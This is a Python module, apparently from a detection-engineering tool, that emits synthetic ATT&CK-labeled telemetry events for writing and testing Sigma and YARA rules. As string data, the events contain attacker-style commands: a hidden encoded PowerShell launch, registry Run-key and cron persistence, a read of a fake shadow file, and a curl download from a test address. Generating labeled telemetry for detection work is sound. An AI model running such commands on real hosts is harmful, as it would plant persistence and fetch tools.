"""Attack library: ATT&CK-mapped, benign *behavior* emulations.

IMPORTANT — SAFETY: nothing here is malware. Each technique produces telemetry
that *looks like* an attacker's footprint (suspicious process trees, encoded
command lines, marker-file writes, beacon-shaped network events) using clearly
benign, labeled payloads. The purpose is to generate ground-truth-labeled
telemetry so detections can be written and measured. See docs/threat_model.md.

Each technique is a callable that, given a clock and RNG, returns a list of
:class:`ruleforge.schema.Event` objects labeled with its ATT&CK technique id.
"""

from __future__ import annotations

import random
from dataclasses import dataclass
from typing import Callable, List

from .schema import Event


@dataclass
class Technique:
    """A single emulated attacker behavior mapped to ATT&CK."""

    attack_id: str          # e.g. "T1059.001"
    name: str               # human-readable
    tactic: str             # ATT&CK tactic
    rule_type: str          # "sigma" | "yara"
    signature: str          # short description of the telemetry signature
    emit: Callable[["EmitCtx"], List[Event]]


@dataclass
class EmitCtx:
    now: float
    rng: random.Random
    host: str = "lab-host-01"
    user: str = "analyst"


# --------------------------------------------------------------------------- #
# Individual technique emulators
# --------------------------------------------------------------------------- #
def _t1059_001_powershell_encoded(ctx: EmitCtx) -> List[Event]:
    """T1059.001 — PowerShell with an encoded command (benign payload)."""
    # A harmless base64 of "Write-Output RuleForge-benign-marker"
    enc = "VwByAGkAdABlAC0ATwB1AHQAcAB1AHQAIABSAHUAbABlAEYAbwByAGcAZQA="
    return [
        Event(
            timestamp=ctx.now,
            event_type="process_creation",
            host=ctx.host,
            user=ctx.user,
            image="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            process_name="powershell.exe",
            command_line=f"powershell.exe -nop -w hidden -enc {enc}",
            parent_image="C:\\Windows\\System32\\cmd.exe",
            parent_name="cmd.exe",
            pid=ctx.rng.randint(2000, 9000),
            ppid=ctx.rng.randint(500, 1999),
            label="attack",
            technique="T1059.001",
        )
    ]


def _t1082_system_discovery(ctx: EmitCtx) -> List[Event]:
    """T1082 — System Information Discovery via native tooling."""
    events = []
    for cmd, img in (
        ("systeminfo", "C:\\Windows\\System32\\systeminfo.exe"),
        ("whoami /all", "C:\\Windows\\System32\\whoami.exe"),
        ("net user", "C:\\Windows\\System32\\net.exe"),
    ):
        events.append(
            Event(
                timestamp=ctx.now,
                event_type="process_creation",
                host=ctx.host,
                user=ctx.user,
                image=img,
                process_name=img.rsplit("\\", 1)[-1],
                command_line=cmd,
                parent_image="C:\\Windows\\System32\\cmd.exe",
                parent_name="cmd.exe",
                pid=ctx.rng.randint(2000, 9000),
                ppid=ctx.rng.randint(500, 1999),
                label="attack",
                technique="T1082",
            )
        )
        ctx.now += ctx.rng.uniform(0.2, 1.0)
    return events


def _t1547_001_registry_run_key(ctx: EmitCtx) -> List[Event]:
    """T1547.001 — Persistence via a Run key (benign marker value)."""
    return [
        Event(
            timestamp=ctx.now,
            event_type="registry_set",
            host=ctx.host,
            user=ctx.user,
            registry_key=(
                "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\RuleForge"
            ),
            registry_value="C:\\Users\\Public\\ruleforge_marker.exe",
            process_name="reg.exe",
            image="C:\\Windows\\System32\\reg.exe",
            command_line=(
                "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run "
                "/v RuleForge /t REG_SZ /d C:\\Users\\Public\\ruleforge_marker.exe /f"
            ),
            parent_name="cmd.exe",
            label="attack",
            technique="T1547.001",
        )
    ]


def _t1053_003_cron_persistence(ctx: EmitCtx) -> List[Event]:
    """T1053.003 — Persistence via cron (benign marker job)."""
    return [
        Event(
            timestamp=ctx.now,
            event_type="file_write",
            host=ctx.host,
            user=ctx.user,
            target_filename="/etc/cron.d/ruleforge_marker",
            file_marker="RULEFORGE_CRON_MARKER",
            process_name="sh",
            image="/bin/sh",
            command_line="sh -c 'echo \"* * * * * root /tmp/rf_marker.sh\" > /etc/cron.d/ruleforge_marker'",
            parent_name="bash",
            label="attack",
            technique="T1053.003",
        )
    ]


def _t1003_credential_access(ctx: EmitCtx) -> List[Event]:
    """T1003 — OS Credential Access pattern (benign read of a shadow-like file)."""
    return [
        Event(
            timestamp=ctx.now,
            event_type="process_creation",
            host=ctx.host,
            user=ctx.user,
            image="/usr/bin/cat",
            process_name="cat",
            command_line="cat /tmp/ruleforge_fake_shadow",
            parent_image="/bin/bash",
            parent_name="bash",
            label="attack",
            technique="T1003",
        )
    ]


def _t1071_c2_beacon(ctx: EmitCtx) -> List[Event]:
    """T1071 — Application-layer C2 beacon (regular, low-jitter interval)."""
    events = []
    interval = 30.0
    for _ in range(6):
        events.append(
            Event(
                timestamp=ctx.now,
                event_type="network_connection",
                host=ctx.host,
                user=ctx.user,
                process_name="rf_agent",
                image="/tmp/rf_agent",
                dest_ip="203.0.113.10",   # TEST-NET-3, non-routable
                dest_port=443,
                bytes_sent=ctx.rng.randint(180, 260),  # small, uniform beacons
                beacon_interval=interval,
                label="attack",
                technique="T1071",
            )
        )
        ctx.now += interval + ctx.rng.uniform(-1.0, 1.0)  # low jitter
    return events


def _t1105_ingress_tool_transfer(ctx: EmitCtx) -> List[Event]:
    """T1105 — Ingress Tool Transfer via curl to a marker file."""
    return [
        Event(
            timestamp=ctx.now,
            event_type="process_creation",
            host=ctx.host,
            user=ctx.user,
            image="/usr/bin/curl",
            process_name="curl",
            command_line="curl -s http://203.0.113.10/rf_marker -o /tmp/rf_marker",
            parent_image="/bin/bash",
            parent_name="bash",
            label="attack",
            technique="T1105",
        ),
        Event(
            timestamp=ctx.now + 0.4,
            event_type="file_write",
            host=ctx.host,
            user=ctx.user,
            target_filename="/tmp/rf_marker",
            file_marker="RULEFORGE_DROPPER_MARKER",
            process_name="curl",
            label="attack",
            technique="T1105",
        ),
    ]


# --------------------------------------------------------------------------- #
# Registry
# --------------------------------------------------------------------------- #
def build_library() -> List[Technique]:
    """Return the full ATT&CK-mapped technique library."""
    return [
        Technique(
            "T1059.001", "PowerShell Encoded Command", "Execution", "sigma",
            "powershell.exe with -enc/-EncodedCommand and hidden window",
            _t1059_001_powershell_encoded,
        ),
        Technique(
            "T1082", "System Information Discovery", "Discovery", "sigma",
            "systeminfo/whoami/net spawned from cmd.exe in quick succession",
            _t1082_system_discovery,
        ),
        Technique(
            "T1547.001", "Registry Run Key Persistence", "Persistence", "sigma",
            "reg add to CurrentVersion\\Run",
            _t1547_001_registry_run_key,
        ),
        Technique(
            "T1053.003", "Cron Job Persistence", "Persistence", "sigma",
            "write to /etc/cron.d/*",
            _t1053_003_cron_persistence,
        ),
        Technique(
            "T1003", "OS Credential Access", "Credential Access", "sigma",
            "read of shadow-like credential file",
            _t1003_credential_access,
        ),
        Technique(
            "T1071", "C2 Beacon", "Command and Control", "sigma",
            "regular low-jitter small outbound connections",
            _t1071_c2_beacon,
        ),
        Technique(
            "T1105", "Ingress Tool Transfer", "Command and Control", "yara",
            "curl download + dropped marker file",
            _t1105_ingress_tool_transfer,
        ),
    ]


LIBRARY = {t.attack_id: t for t in build_library()}
